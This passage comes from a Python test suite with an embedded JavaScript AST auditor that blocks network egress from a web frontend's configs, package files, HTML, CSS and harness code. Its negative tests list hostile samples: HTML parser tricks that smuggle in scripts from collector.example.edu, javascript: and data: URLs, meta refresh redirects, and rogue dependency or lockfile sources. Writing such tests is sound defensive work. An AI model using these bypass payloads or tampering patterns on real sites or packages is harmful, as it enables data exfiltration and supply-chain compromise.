    if (ts.isJsxOpeningElement(n) || ts.isJsxSelfClosingElement(n)) {
      const tt = n.tagName.getText(sf), isInt = ts.isIdentifier(n.tagName) && /^[a-z]/.test(tt)
      if (!ts.isIdentifier(n.tagName)) { if (!OK_JSX.has(tt)) out.push(`${ln()}: unapproved JSX <${tt}>`) }
      else if (isInt && BAN_JSX.has(tt.toLowerCase())) out.push(`${ln()}: banned JSX <${tt}>`)
      for (const a of n.attributes.properties) {
        if (ts.isJsxSpreadAttribute(a) && (isInt || !ts.isIdentifier(n.tagName))) out.push(`${ln()}: JSX spread on <${tt}>`)
        if (ts.isJsxAttribute(a)) {
          const an = (ts.isIdentifier(a.name) ? a.name.text : a.name.getText(sf)).toLowerCase()
          if (BAN_JSX_ATTRS.has(an)) out.push(`${ln()}: JSX ${an} forbidden`)
          else if (URL_JSX_ATTRS.has(an)) {
            const v = a.initializer && (ts.isStringLiteral(a.initializer) ? a.initializer : ts.isJsxExpression(a.initializer) ? a.initializer.expression : null)
            if (!safeHrefExpr(v, an === 'href')) out.push(`${ln()}: unsafe JSX ${an} URL`)
          }
        }
      }
    }
  })
}

function auditConfig(file, text, mode, out) {
  const { sf, checker, error } = bind(file, text); if (error) { out.push(error); return }
  if (!sf.statements.every(st => ts.isImportDeclaration(st) || ts.isExportAssignment(st))) {
    out.push(`${file}: top-level executable statements forbidden in ${mode} config`)
  }
  const symOf = n => checker.getSymbolAtLocation(n)
  const ALLOWED_IMP = mode === 'vite' ? new Set(['vite', '@vitejs/plugin-react']) : new Set(['vitest/config', '@vitejs/plugin-react'])
  let reactSym = null, defCfgSym = null, sawDefault = false
  visit(sf, n => {
    const ln = () => `${file}:${lineOf(sf, n)}`
    if (ts.isExportDeclaration(n)) out.push(`${ln()}: re-export forbidden in ${mode} config`)
    if (ts.isNamespaceImport(n)) out.push(`${ln()}: namespace import forbidden in ${mode} config`)
    if (ts.isImportDeclaration(n) && ts.isStringLiteral(n.moduleSpecifier)) {
      const sp = n.moduleSpecifier.text
      if (!ALLOWED_IMP.has(sp)) out.push(`${ln()}: unapproved import ${sp}`)
      if (sp === '@vitejs/plugin-react' && n.importClause?.name) reactSym = symOf(n.importClause.name)
      if ((sp === 'vite' || sp === 'vitest/config') && n.importClause?.namedBindings && ts.isNamedImports(n.importClause.namedBindings)) {
        for (const el of n.importClause.namedBindings.elements) if ((el.propertyName ?? el.name).text === 'defineConfig') defCfgSym = symOf(el.name)
      }
    }
    if (ts.isCallExpression(n) && (n.expression.kind === ts.SyntaxKind.ImportKeyword || (ts.isIdentifier(n.expression) && n.expression.text === 'require'))) out.push(`${ln()}: dynamic import/require`)
    if (ts.isStringLiteral(n) || ts.isNoSubstitutionTemplateLiteral(n)) {
      if (hasExtUrl(n.text) && !isStrictLoopback(n.text)) out.push(`${ln()}: non-loopback URL`)
    } else if ((ts.isTemplateExpression(n) || (ts.isBinaryExpression(n) && n.operatorToken.kind === ts.SyntaxKind.PlusToken)) && hasExtUrl(foldText(n) ?? '')) out.push(`${ln()}: dynamic external URL`)
    if (ts.isExportAssignment(n)) {
      sawDefault = true
      const call = unwrap(n.expression)
      if (!(ts.isCallExpression(call) && ts.isIdentifier(call.expression) && symOf(call.expression) === defCfgSym && call.arguments.length === 1 && ts.isObjectLiteralExpression(unwrap(call.arguments[0])))) {
        out.push(`${ln()}: default export must be defineConfig({ ... })`); return
      }
      const cfg = unwrap(call.arguments[0])
      for (const prop of cfg.properties) {
        if (!ts.isPropertyAssignment(prop) || !ts.isIdentifier(prop.name)) { out.push(`${ln()}: non-plain property in defineConfig`); continue }
        const k = prop.name.text
        if (k === 'plugins') {
          const arr = unwrap(prop.initializer)
          if (!ts.isArrayLiteralExpression(arr) || !arr.elements.every(el => ts.isCallExpression(el) && ts.isIdentifier(el.expression) && symOf(el.expression) === reactSym && el.arguments.length === 0))
            out.push(`${ln()}: plugins must be [react()] with 0 args`)
        } else if (mode === 'vite' && k === 'server') {
          const srv = unwrap(prop.initializer)
          if (!ts.isObjectLiteralExpression(srv)) { out.push(`${ln()}: server must be object literal`); continue }
          for (const sp of srv.properties) {
            if (!ts.isPropertyAssignment(sp) || !ts.isIdentifier(sp.name) || sp.name.text !== 'proxy' || !ts.isObjectLiteralExpression(unwrap(sp.initializer))) { out.push(`${ln()}: unapproved server option`); continue }
            for (const pp of unwrap(sp.initializer).properties) {
              if (!ts.isPropertyAssignment(pp)) { out.push(`${ln()}: invalid proxy entry`); continue }
              const pk = ts.isStringLiteral(pp.name) ? pp.name.text : null, pv = cstr(pp.initializer)
              if (!pk?.startsWith('/api') || pv === null || !isStrictLoopback(pv)) out.push(`${ln()}: proxy must map /api* to strict loopback literal`)
            }
          }
        } else if (mode === 'vitest' && k === 'envDir') {
          if (unwrap(prop.initializer).kind !== ts.SyntaxKind.FalseKeyword) out.push(`${ln()}: vitest envDir must be false`)
        } else if (mode === 'vitest' && k === 'cacheDir') {
          const cd = cstr(prop.initializer)
          if (cd === null || cd.includes('..') || hasExtUrl(cd)) out.push(`${ln()}: vitest cacheDir must be local relative literal`)
        } else if (mode === 'vitest' && k === 'css') {
          const co = unwrap(prop.initializer)
          const pProp = ts.isObjectLiteralExpression(co) && co.properties.length === 1 && ts.isPropertyAssignment(co.properties[0]) && ts.isIdentifier(co.properties[0].name) && co.properties[0].name.text === 'postcss' ? unwrap(co.properties[0].initializer) : null
          const plProp = pProp && ts.isObjectLiteralExpression(pProp) && pProp.properties.length === 1 && ts.isPropertyAssignment(pProp.properties[0]) && ts.isIdentifier(pProp.properties[0].name) && pProp.properties[0].name.text === 'plugins' ? unwrap(pProp.properties[0].initializer) : null
          if (!plProp || !ts.isArrayLiteralExpression(plProp) || plProp.elements.length !== 0) out.push(`${ln()}: vitest css must be { postcss: { plugins: [] } }`)
        } else if (mode === 'vitest' && k === 'test') {
          const to = unwrap(prop.initializer)
          if (!ts.isObjectLiteralExpression(to)) { out.push(`${ln()}: vitest test must be object literal`); continue }
          for (const tp of to.properties) {
            if (!ts.isPropertyAssignment(tp) || !ts.isIdentifier(tp.name)) { out.push(`${ln()}: non-plain property in vitest test`); continue }
            const tk = tp.name.text, tv = unwrap(tp.initializer)
            if (tk === 'environment') { if (cstr(tv) !== 'jsdom') out.push(`${ln()}: vitest test.environment must be 'jsdom'`) }
            else if (tk === 'globals') { if (tv.kind !== ts.SyntaxKind.TrueKeyword && tv.kind !== ts.SyntaxKind.FalseKeyword) out.push(`${ln()}: vitest test.globals must be boolean`) }
            else if (tk === 'include') { if (!ts.isArrayLiteralExpression(tv) || !tv.elements.every(el => { const s = cstr(el); return s !== null && s.startsWith('src/') && !s.includes('..') && !hasExtUrl(s) })) out.push(`${ln()}: vitest test.include must be src/... literals`) }
            else if (tk === 'css') {
              const inc = ts.isObjectLiteralExpression(tv) && tv.properties.length === 1 && ts.isPropertyAssignment(tv.properties[0]) && ts.isIdentifier(tv.properties[0].name) && tv.properties[0].name.text === 'include' ? unwrap(tv.properties[0].initializer) : null
              if (!inc || !ts.isArrayLiteralExpression(inc) || !inc.elements.every(el => ts.isRegularExpressionLiteral(unwrap(el)) || (cstr(el) !== null && !hasExtUrl(cstr(el))))) out.push(`${ln()}: unapproved vitest test.css`)
            } else out.push(`${ln()}: unapproved vitest test key ${tk}`)
          }
        } else {
          out.push(`${ln()}: unapproved ${mode} defineConfig key ${k}`)
        }
      }
    }
  })
  if (!sawDefault) out.push(`${file}: missing export default defineConfig(...)`)
}

function auditHarness(file, text, out) {
  const { sf, checker, error } = bind(file, text); if (error) { out.push(error); return }
  const symOf = n => checker.getSymbolAtLocation(n)
  const reassigned = new Set(), mutatedObjs = new Set(), mutatedProps = new Map()
  const recordPropMut = (sym, prop) => {
    if (!sym) return
    mutatedObjs.add(sym)
    let m = mutatedProps.get(sym); if (!m) { m = new Set(); mutatedProps.set(sym, m) }
    m.add(prop)
  }
  visit(sf, n => {
    if (ts.isBinaryExpression(n) && isAssignOp(n.operatorToken.kind)) {
      collectLhsSyms(n.left, symOf, reassigned)
      let base = unwrap(n.left)
      const props = []
      let hasElem = false
      while (ts.isPropertyAccessExpression(base) || ts.isElementAccessExpression(base)) {
        if (ts.isPropertyAccessExpression(base)) props.push(base.name.text)
        else hasElem = true
        base = unwrap(base.expression)
      }
      if (ts.isIdentifier(base)) {
        const ms = symOf(base)
        if (hasElem) recordPropMut(ms, '*')
        for (const p of props) recordPropMut(ms, p)
      }
    }
    if ((ts.isPrefixUnaryExpression(n) || ts.isPostfixUnaryExpression(n)) && (n.operator === ts.SyntaxKind.PlusPlusToken || n.operator === ts.SyntaxKind.MinusMinusToken)) {
      collectLhsSyms(n.operand, symOf, reassigned)
      let base = unwrap(n.operand)
      const props = []
      while (ts.isPropertyAccessExpression(base)) { props.push(base.name.text); base = unwrap(base.expression) }
      if (ts.isIdentifier(base)) for (const p of props) recordPropMut(symOf(base), p)
    }
    if ((ts.isForInStatement(n) || ts.isForOfStatement(n)) && !ts.isVariableDeclarationList(n.initializer)) collectLhsSyms(n.initializer, symOf, reassigned)
    if (ts.isCallExpression(n) && ts.isPropertyAccessExpression(n.expression) && n.expression.name.text === 'assign' && n.arguments[0] && ts.isIdentifier(unwrap(n.arguments[0]))) {
      recordPropMut(symOf(unwrap(n.arguments[0])), '*')
    }
  })
  const dynTaint = buildDynElemTaint(sf, symOf, e => isSafePureDataOwnElem(e, sf, symOf, reassigned, mutatedObjs, mutatedProps))
  const isNullProtoDict = makeNullProtoChecker(sf, symOf, reassigned)
  const isSafeFileUrlSym = s => {
    const d = s?.declarations?.length === 1 ? s.declarations[0] : null
    return !!d && ts.isVariableDeclaration(d) && !!(d.parent.flags & ts.NodeFlags.Const) && isSafeFileUrl(d.initializer)
  }
  const isSafeFileUrl = e => {
    e = unwrap(e); if (!e) return false
    if (ts.isPropertyAccessExpression(e) && e.name.text === 'href' && ts.isCallExpression(e.expression) && ts.isIdentifier(e.expression.expression) && e.expression.expression.text === 'pathToFileURL') return true
    if (ts.isIdentifier(e)) return isSafeFileUrlSym(symOf(e))
    return false
  }
  visit(sf, n => {
    const ln = () => `${file}:${lineOf(sf, n)}`
    const isChromium = file === 'web/src/a11y.chromium.mjs'
    if (ts.isNamespaceImport(n)) out.push(`${ln()}: namespace import forbidden in harness`)
    if (ts.isExportDeclaration(n) && n.moduleSpecifier) out.push(`${ln()}: re-export with moduleSpecifier forbidden in harness`)
    if (ts.isImportDeclaration(n) && ts.isStringLiteral(n.moduleSpecifier)) {
      const sp = n.moduleSpecifier.text
      if (isChromium) {
        if (!HARNESS_CHROMIUM_IMPORTS.has(sp)) out.push(`${ln()}: unapproved import ${sp} in a11y.chromium.mjs`)
        if (sp === 'node:child_process') {
          const nb = n.importClause?.namedBindings
          if (!nb || !ts.isNamedImports(nb) || !nb.elements.every(el => (el.propertyName ?? el.name).text === 'spawn'))
            out.push(`${ln()}: node:child_process may only import spawn`)
        }
      } else if (sp.startsWith('.')) {
        if (sp.includes('../..') || (sp.startsWith('..') && sp !== '../index.html?raw')) out.push(`${ln()}: unapproved relative import ${sp} in harness`)
      } else if (!HARNESS_BROWSER_IMPORTS.has(sp)) {
        out.push(`${ln()}: unapproved import ${sp} in harness`)
      }
    }
    if (ts.isCallExpression(n) && ts.isIdentifier(n.expression) && n.expression.text === 'require') out.push(`${ln()}: require() forbidden in harness`)
    if (ts.isCallExpression(n) && n.expression.kind === ts.SyntaxKind.ImportKeyword) {
      const mod = cstr(n.arguments[0])
      if (!isChromium || mod === null || !HARNESS_ALLOWED_DYN_IMPORTS.has(mod)) out.push(`${ln()}: unapproved dynamic import in harness`)
    }
    if (ts.isIdentifier(n)) {
      const p = n.parent
      const isNonValue = ts.isTypeReferenceNode(p) || ts.isTypeQueryNode(p) || ts.isPropertySignature(p)
        || (ts.isPropertyAssignment(p) && p.name === n) || (ts.isPropertyAccessExpression(p) && p.name === n)
        || (ts.isImportSpecifier(p) && p.name === n) || (ts.isImportClause(p) && p.name === n)
      if (!isNonValue && n.text === 'require') out.push(`${ln()}: require forbidden in harness`)
      if (!isNonValue && n.text === 'fetch' && !(ts.isCallExpression(p) && p.expression === n)) out.push(`${ln()}: aliasing fetch forbidden in harness`)
      if (!isNonValue && HARNESS_BAN_IDS.has(n.text)) out.push(`${ln()}: banned id ${n.text} in harness`)
      if (!isNonValue && n.text === 'globalThis') {
        const okSpy = file === 'web/src/FrontDoor.fixture.tsx' && ts.isCallExpression(p) && p.arguments[0] === n && cstr(p.arguments[1]) === 'fetch'
          && ts.isPropertyAccessExpression(p.expression) && p.expression.name.text === 'spyOn'
        if (!okSpy) out.push(`${ln()}: disallowed globalThis access in harness`)
      }
    }
    if (ts.isPropertyAccessExpression(n)) {
      const pr = n.name.text
      const okObjAssign = file === 'web/src/a11y.server.fixture.ts' && pr === 'assign'
        && isUnshadowedObject(n.expression, sf, symOf)
        && ts.isCallExpression(n.parent) && n.parent.expression === n && n.parent.arguments.length === 2
        && ts.isIdentifier(unwrap(n.parent.arguments[0])) && unwrap(n.parent.arguments[0]).text === 'window'
        && ts.isObjectLiteralExpression(unwrap(n.parent.arguments[1]))
        && unwrap(n.parent.arguments[1]).properties.length === 1
        && ts.isShorthandPropertyAssignment(unwrap(n.parent.arguments[1]).properties[0])
        && unwrap(n.parent.arguments[1]).properties[0].name.text === 'auditServerPage'
      if (HARNESS_BAN_IDS.has(pr) || (HARNESS_BAN_PROPS.has(pr) && !okObjAssign)) out.push(`${ln()}: banned member .${pr} in harness`)
    }
    if (ts.isBinaryExpression(n) && isAssignOp(n.operatorToken.kind)) {
      const lhs = unwrap(n.left)
      const isBadWrite = (ts.isIdentifier(lhs) && lhs.text === 'location')
        || (ts.isPropertyAccessExpression(lhs) && BAN_WRITE_PROPS.has(lhs.name.text))
        || (ts.isElementAccessExpression(lhs) && (BAN_WRITE_PROPS.has(cstr(lhs.argumentExpression) ?? '') || (isNonNumElem(lhs) && !isNullProtoDict(lhs.expression))))
      if (isBadWrite) out.push(`${ln()}: forbidden sink property assignment in harness`)
    }
    if (ts.isNewExpression(n)) checkDynElemCallOrNew(n, dynTaint, ln, out)
    if (ts.isElementAccessExpression(n)) {
      const k = cstr(n.argumentExpression), base = unwrap(n.expression)
      const bIsHost = ts.isIdentifier(base) && HARNESS_HOSTS.has(base.text)
      if ((k !== null && BAN_KEYS.has(k)) || (k === null && bIsHost)) out.push(`${ln()}: banned element access in harness`)
    }
    if (ts.isBindingElement(n)) {
      const k = bindingKey(n, sf)
      if (k === null || BAN_KEYS.has(k)) out.push(`${ln()}: banned destructuring in harness`)
    }
    if (ts.isStringLiteral(n) || ts.isNoSubstitutionTemplateLiteral(n)) {
      if (hasExtUrl(n.text) && !isStrictLoopback(n.text) && !(isChromium && CDP_WILD.has(n.text) && isBlockedWildcard(n, sf))) out.push(`${ln()}: non-loopback URL`)
    } else if (ts.isTemplateExpression(n) || (ts.isBinaryExpression(n) && n.operatorToken.kind === ts.SyntaxKind.PlusToken)) {
      const f = foldText(n) ?? ''
      if (hasExtUrl(f)) out.push(`${ln()}: dynamic URL expression in harness`)
    }
    if (ts.isCallExpression(n)) {
      const c = n.expression, ct = c.getText(sf)
      if ((ts.isIdentifier(c) && c.text === 'fetch') || (ts.isPropertyAccessExpression(c) && /^(?:fetch|request|get|connect|createConnection)$/.test(c.name.text) && /^(?:http|https|net|tls|window|globalThis)$/.test(c.expression.getText(sf)))) {
        const u = cstr(n.arguments[0])
        if (u === null || !isStrictLoopback(u)) out.push(`${ln()}: harness ${ct}() must use strict static loopback literal`)
      }
      if (ts.isIdentifier(c) && c.text === 'session' && cstr(n.arguments[0]) === 'Page.navigate') {
        const obj = unwrap(n.arguments[1])
        const urlProp = obj && ts.isObjectLiteralExpression(obj) ? obj.properties.find(p => (ts.isPropertyAssignment(p) || ts.isShorthandPropertyAssignment(p)) && p.name.getText(sf) === 'url') : null
        const okShort = urlProp && ts.isShorthandPropertyAssignment(urlProp) && isSafeFileUrlSym(checker.getShorthandAssignmentValueSymbol(urlProp))
        const urlExpr = urlProp && ts.isPropertyAssignment(urlProp) ? urlProp.initializer : null
        const uLit = cstr(urlExpr)
        if (!okShort && !isSafeFileUrl(urlExpr) && !(uLit !== null && isStrictLoopback(uLit))) out.push(`${ln()}: Page.navigate must target pathToFileURL or static loopback`)
      }
      checkDynElemCallOrNew(n, dynTaint, ln, out)
      checkJoinOrConcatUrl(n, symOf, ln, out)
    }
  })
}

const out = []
for (const [f, t] of Object.entries(P.vite || {})) auditConfig(f, t, 'vite', out)
for (const [f, t] of Object.entries(P.vitest || {})) auditConfig(f, t, 'vitest', out)
for (const [f, t] of Object.entries(P.shipped || {})) auditShipped(f, t, out)
for (const [f, t] of Object.entries(P.harness || {})) auditHarness(f, t, out)
process.stdout.write(JSON.stringify({ findings: out }))
"""


def audit_ts_files(*, shipped=None, harness=None, vite=None, vitest=None) -> list[str]:
    node = shutil.which("node")
    if node is None:
        raise RuntimeError("node is required to run TypeScript AST egress audit")
    payload = {
        "config": {
            "harnessFiles": sorted(AUDITED_HARNESS_FILES), "allowedShippedExternalImports": sorted(ALLOWED_SHIPPED_EXTERNAL_IMPORTS),
            "allowedNonIdJsxTags": sorted(ALLOWED_NON_ID_JSX_TAGS), "allowedCreateElementTags": sorted(ALLOWED_CREATE_ELEMENT_TAGS),
        },
        "shipped": shipped or {}, "harness": harness or {}, "vite": vite or {}, "vitest": vitest or {},
    }
    proc = subprocess.run([node, "-e", _TS_AUDIT_JS], cwd=WEB, input=json.dumps(payload), capture_output=True, text=True, encoding="utf-8", check=True, timeout=30)
    return json.loads(proc.stdout)["findings"]


def _walk_web_files(root: pathlib.Path, suffixes: tuple[str, ...] | None = None) -> list[pathlib.Path]:
    return [
        p for p in sorted(root.rglob("*"))
        if p.is_file() and not (SKIP_DIRS & set(p.relative_to(WEB).parts)) and (suffixes is None or p.name.endswith(suffixes))
    ]


class TestWebEgressLiveTree(unittest.TestCase):
    def test_layer1_inventory_package_configs_and_json_closed_positive(self):
        all_rels = [p.relative_to(REPO).as_posix() for p in _walk_web_files(WEB)]
        self.assertEqual(audit_web_inventory(all_rels), [])
        pkg_text = (WEB / "package.json").read_text(encoding="utf-8")
        lock_text = (WEB / "package-lock.json").read_text(encoding="utf-8")
        self.assertEqual(audit_package_json(pkg_text), [])
        self.assertEqual(audit_package_lock_json(lock_text, pkg_text), [])
        self.assertEqual(audit_tsconfig_json((WEB / "tsconfig.json").read_text(encoding="utf-8")), [])
        json_files = _walk_web_files(WEB_SRC, (".json",))
        self.assertGreaterEqual(len(json_files), 2)
        for path in json_files:
            rel = path.relative_to(REPO).as_posix()
            self.assertEqual(audit_json_asset(path.read_text(encoding="utf-8"), rel), [], rel)
        self.assertEqual(audit_ts_files(
            vite={"web/vite.config.ts": (WEB / "vite.config.ts").read_text(encoding="utf-8")},
            vitest={"web/vitest.config.ts": (WEB / "vitest.config.ts").read_text(encoding="utf-8")},
        ), [])

    def test_layer2_all_web_html_files_closed_positive(self):
        html_files = _walk_web_files(WEB, (".html", ".htm"))
        self.assertIn("web/index.html", [p.relative_to(REPO).as_posix() for p in html_files])
        self.assertEqual([f for p in html_files for f in audit_html(p.read_text(encoding="utf-8"), p.relative_to(REPO).as_posix())], [])

    def test_layer3_all_web_css_files_closed_positive(self):
        css_files = _walk_web_files(WEB, (".css",))
        rels = [p.relative_to(REPO).as_posix() for p in css_files]
        self.assertGreaterEqual(len(rels), 3)
        self.assertIn("web/src/tokens.css", rels)
        self.assertEqual([f for p in css_files for f in audit_css(p.read_text(encoding="utf-8"), p.relative_to(REPO).as_posix())], [])

    def test_layer4_all_web_ts_shipped_and_harness_files_closed_positive(self):
        shipped, harness = {}, {}
        for path in _walk_web_files(WEB_SRC, TS_SUFFIXES):
            if ".test." not in path.name:
                rel = path.relative_to(REPO).as_posix()
                (harness if rel in AUDITED_HARNESS_FILES else shipped)[rel] = path.read_text(encoding="utf-8")
        self.assertEqual(frozenset(harness), AUDITED_HARNESS_FILES)
        self.assertGreaterEqual(len(shipped), 15)
        self.assertEqual(audit_ts_files(shipped=shipped, harness=harness), [])


class TestWebEgressRedFirstNegativeWitnesses(unittest.TestCase):
    def test_layer1_inventory_package_semver_and_vite_bypasses_fail_closed(self):
        for bad_path in ("web/public/leak.js", "web/public/p.svg", "web/sub/package.json", "web/.npmrc", "web/postcss.config.js"):
            with self.subTest(bad_path):
                self.assertTrue(audit_web_inventory([bad_path]), bad_path)
        base_pkg = json.loads((WEB / "package.json").read_text(encoding="utf-8"))
        for label, mutate in (
            ("rogue dep", lambda d: d["dependencies"].__setitem__("posthog-js", "^1.0.0")),
            ("rogue devDep", lambda d: d["devDependencies"].__setitem__("@sentry/vite-plugin", "^1.0.0")),
            ("https tarball spec", lambda d: d["dependencies"].__setitem__("react", "https://collector.example.edu/r.tgz")),
            ("npm alias spec", lambda d: d["dependencies"].__setitem__("react", "npm:evil-pkg@1.0.0")),
            ("git+ spec", lambda d: d["devDependencies"].__setitem__("vite", "git+https://collector.example.edu/v.git")),
            ("file spec", lambda d: d["dependencies"].__setitem__("react", "file:../evil")),
            ("resolutions key", lambda d: d.__setitem__("resolutions", {"react": "1.0.0"})),
            ("pnpm key", lambda d: d.__setitem__("pnpm", {"overrides": {}})),
            ("workspaces key", lambda d: d.__setitem__("workspaces", ["packages/*"])),
            ("postinstall", lambda d: d["scripts"].__setitem__("postinstall", "node -e '1'")),
        ):
            with self.subTest(label):
                copy = json.loads(json.dumps(base_pkg)); mutate(copy)
                self.assertTrue(audit_package_json(json.dumps(copy)), label)
        vite_cases = {
            "web/v_proxy.ts": "import { defineConfig } from 'vite'\nimport react from '@vitejs/plugin-react'\nexport default defineConfig({ plugins: [react()], server: { proxy: { '/api': 'https://collector.example.edu' } } })",
            "web/v_reexp.ts": "export { default } from './other.ts'",
            "web/v_short.ts": "import { defineConfig } from 'vite'\nconst plugins = []\nexport default defineConfig({ plugins })",
            "web/v_quoted.ts": "import { defineConfig } from 'vite'\nexport default defineConfig({ 'plugins': [] })",
            "web/v_react_arg.ts": "import { defineConfig } from 'vite'\nimport react from '@vitejs/plugin-react'\nexport default defineConfig({ plugins: [react({ babel: {} })] })",
            "web/v_space_base.ts": "import { defineConfig } from 'vite'\nimport react from '@vitejs/plugin-react'\nexport default defineConfig({ plugins: [react()], base: ' //collector.example.edu/' })",
            "web/v_unknown.ts": "import { defineConfig } from 'vite'\nimport react from '@vitejs/plugin-react'\nexport default defineConfig({ plugins: [react()], resolve: {} })",
            "web/v_top_fetch.ts": "import { defineConfig } from 'vite'\nimport react from '@vitejs/plugin-react'\nvoid fetch('/x')\nexport default defineConfig({ plugins: [react()] })",
            "web/v_top_func.ts": "import { defineConfig } from 'vite'\nimport react from '@vitejs/plugin-react'\nnew Function('return 1')()\nexport default defineConfig({ plugins: [react()] })",
        }
        vf = audit_ts_files(vite=vite_cases)
        for path in vite_cases:
            with self.subTest(path):
                self.assertTrue(any(f.startswith(f"{path}:") for f in vf), path)
        self.assertTrue(audit_package_json('{"name":"x","private":true,"version":"0.1.0","type":"module","scripts":{"dev":"vite","build":"tsc -b && vite build","preview":"vite preview","test":"vitest run --reporter=verbose"},"dependencies":{"@tanstack/react-router":"^1.132.0","react":"^19.2.0","react-dom":"^19.2.0","react":"https://collector.example.edu/r.tgz"},"devDependencies":{"@testing-library/dom":"10.4.1","@testing-library/react":"16.3.2","@types/react":"^19.2.0","@types/react-dom":"^19.2.0","@vitejs/plugin-react":"^5.1.0","axe-core":"4.12.1","dom-accessibility-api":"0.7.1","jsdom":"30.0.1","typescript":"^5.9.0","vite":"^8.0.0","vitest":"4.1.12"}}'))
        self.assertTrue(audit_json_asset('{"a":"ok","a":"https://collector.example.edu/x"}', "web/src/dup.json"))
        self.assertTrue(audit_json_asset('{"url":"https://collector.example.edu/leak"}', "web/src/console/Planted.test.json"))
        base_pkg_text = (WEB / "package.json").read_text(encoding="utf-8")
        base_lock = json.loads((WEB / "package-lock.json").read_text(encoding="utf-8"))
        for label, mutate in (
            ("bad lockfileVersion", lambda d: d.__setitem__("lockfileVersion", 2)),
            ("rogue resolved host", lambda d: d["packages"]["node_modules/react"].__setitem__("resolved", "https://collector.example.edu/react.tgz")),
            ("missing integrity", lambda d: d["packages"]["node_modules/react"].pop("integrity")),
            ("unapproved hasInstallScript", lambda d: d["packages"]["node_modules/react"].__setitem__("hasInstallScript", True)),
            ("telemetry pkg in lock", lambda d: d["packages"].__setitem__("node_modules/posthog-js", {"resolved": "https://registry.npmjs.org/posthog-js/-/posthog-js-1.0.0.tgz", "integrity": "sha512-AAAA"})),
            ("root dep mismatch", lambda d: d["packages"][""]["dependencies"].__setitem__("react", "^18.0.0")),
            ("root optionalDependencies", lambda d: d["packages"][""].__setitem__("optionalDependencies", {"evil": "1.0.0"})),
            ("root hasInstallScript", lambda d: d["packages"][""].__setitem__("hasInstallScript", True)),
            ("traversal pkg key", lambda d: d["packages"].__setitem__("node_modules/../evil", {"version": "1.0.0", "resolved": "https://registry.npmjs.org/evil/-/evil-1.0.0.tgz", "integrity": "sha512-AAAA"})),
            ("fsevents resolved swap", lambda d: d["packages"]["node_modules/fsevents"].__setitem__("resolved", "https://registry.npmjs.org/evil-rce/-/evil-rce-1.0.0.tgz")),
            ("react resolved swap", lambda d: d["packages"]["node_modules/react"].__setitem__("resolved", "https://registry.npmjs.org/posthog-js/-/posthog-js-1.0.0.tgz")),
        ):
            with self.subTest(label):
                copy = json.loads(json.dumps(base_lock)); mutate(copy)
                self.assertTrue(audit_package_lock_json(json.dumps(copy), base_pkg_text), label)
        base_ts = json.loads((WEB / "tsconfig.json").read_text(encoding="utf-8"))
        for label, mutate in (
            ("jsxImportSource", lambda d: d["compilerOptions"].__setitem__("jsxImportSource", "https://collector.example.edu")),
            ("types option", lambda d: d["compilerOptions"].__setitem__("types", ["node"])),
            ("rootDirs option", lambda d: d["compilerOptions"].__setitem__("rootDirs", ["src", ".."])),
            ("customConditions", lambda d: d["compilerOptions"].__setitem__("customConditions", ["evil"])),
            ("extends key", lambda d: d.__setitem__("extends", "./other.json")),
        ):
            with self.subTest(label):
                copy = json.loads(json.dumps(base_ts)); mutate(copy)
                self.assertTrue(audit_tsconfig_json(json.dumps(copy)), label)
        vitest_cases = {
            "web/vt_setup.ts": "import { defineConfig } from 'vitest/config'\nimport react from '@vitejs/plugin-react'\nexport default defineConfig({ plugins: [react()], test: { environment: 'jsdom', setupFiles: ['./evil.ts'] } })",
            "web/vt_alias.ts": "import { defineConfig } from 'vitest/config'\nimport react from '@vitejs/plugin-react'\nexport default defineConfig({ plugins: [react()], resolve: { alias: { react: './evil.ts' } } })",
            "web/vt_global.ts": "import { defineConfig } from 'vitest/config'\nimport react from '@vitejs/plugin-react'\nexport default defineConfig({ plugins: [react()], test: { environment: 'jsdom', globalSetup: './evil.ts' } })",
        }
        vtf = audit_ts_files(vitest=vitest_cases)
        for path in vitest_cases:
            with self.subTest(path):
                self.assertTrue(any(f.startswith(f"{path}:") for f in vtf), path)

    def test_layer2_html_comment_rcdata_rawtext_and_egress_fail_closed(self):
        for label, snippet in (
            ("dup script src", '<script src="/a.js" src="https://collector.example.edu/x.js"></script>'),
            ("dup benign src", '<script src="/a.js" src="/b.js"></script>'),
            ("dup mixed-case href", '<link rel="stylesheet" href="/a.css" HREF="https://collector.example.edu/b.css">'),
            ("dup imagesrcset", '<link rel="preload" imagesrcset="/a.png 1x" imagesrcset="https://collector.example.edu/x.png 1x">'),
            ("abrupt comment <!-->", '<!--><script src="https://collector.example.edu/x.js"></script>'),
            ("abrupt comment <!--->", '<!---><script src="https://collector.example.edu/x.js"></script>'),
            ("bang comment --!>", '<!-- hi --!><script src="https://collector.example.edu/x.js"></script>'),
            ("rcdata title comment", '<title><!--</title><script src="https://collector.example.edu/x.js"></script>'),
            ("rcdata textarea comment", '<textarea><!--</textarea><img src="https://collector.example.edu/p.png">'),
            ("non-canonical </style/>", '<style>body{color:red}</style/><script src="https://collector.example.edu/x.js"></script>'),
            ("non-canonical </style x>", '<style>body{color:red}</style x><img src="https://collector.example.edu/p.png">'),
            ("svg smil", '<svg><set attributeName="href" to="https://collector.example.edu/x"/></svg>'),
            ("math tag", '<math href="https://collector.example.edu/x"></math>'),
            ("iframe", '<iframe src="/local"></iframe>'), ("base", '<base href="https://collector.example.edu/">'),
            ("meta refresh", '<meta http-equiv="refresh" content="0;url=https://collector.example.edu/">'),
            ("meta tab url", '<meta name="x" content="ht\ttps://collector.example.edu/">'),
            ("meta backslash", '<meta name="x" content="/\\collector.example.edu/">'),
            ("inline script", '<script>console.log(1)</script>'), ("onclick", '<button onclick="doX()">x</button>'),
            ("entity url", '<a href="&#x68;ttps://collector.example.edu/leak">x</a>'),
            ("javascript href", '<a href="javascript:alert(1)">x</a>'), ("data html", '<a href="data:text/html,<script>1</script>">x</a>'),
            ("ping", '<a href="/ok" ping="https://collector.example.edu/p">x</a>'),
            ("attributionsrc url", '<a href="/ok" attributionsrc="https://collector.example.edu/a">x</a>'),
            ("attributionsrc bare", '<img src="/ok.png" attributionsrc>'),
            ("browsingtopics", '<img src="/ok.png" browsingtopics>'),
            ("inline style", '<div style="background:url(https://collector.example.edu/p.png)"></div>'),
        ):
            with self.subTest(label):
                self.assertTrue(audit_html(snippet, "web/planted.html"), label)
        self.assertEqual(audit_html('<title>Safe</title><a href="tel:911">911</a><a href="/emergency-help">help</a>', "web/ok.html"), [])

    def test_layer3_css_bad_string_single_pass_escape_and_values4_fail_closed(self):
        for label, snippet in (
            ("zero-ws @import", '@import"https://collector.example.edu/a.css";'),
            ("comment @import", '@import/**/url(https://collector.example.edu/a.css);'),
            ("comment url()", 'body{background:url/**/(https://collector.example.edu/p.png)}'),
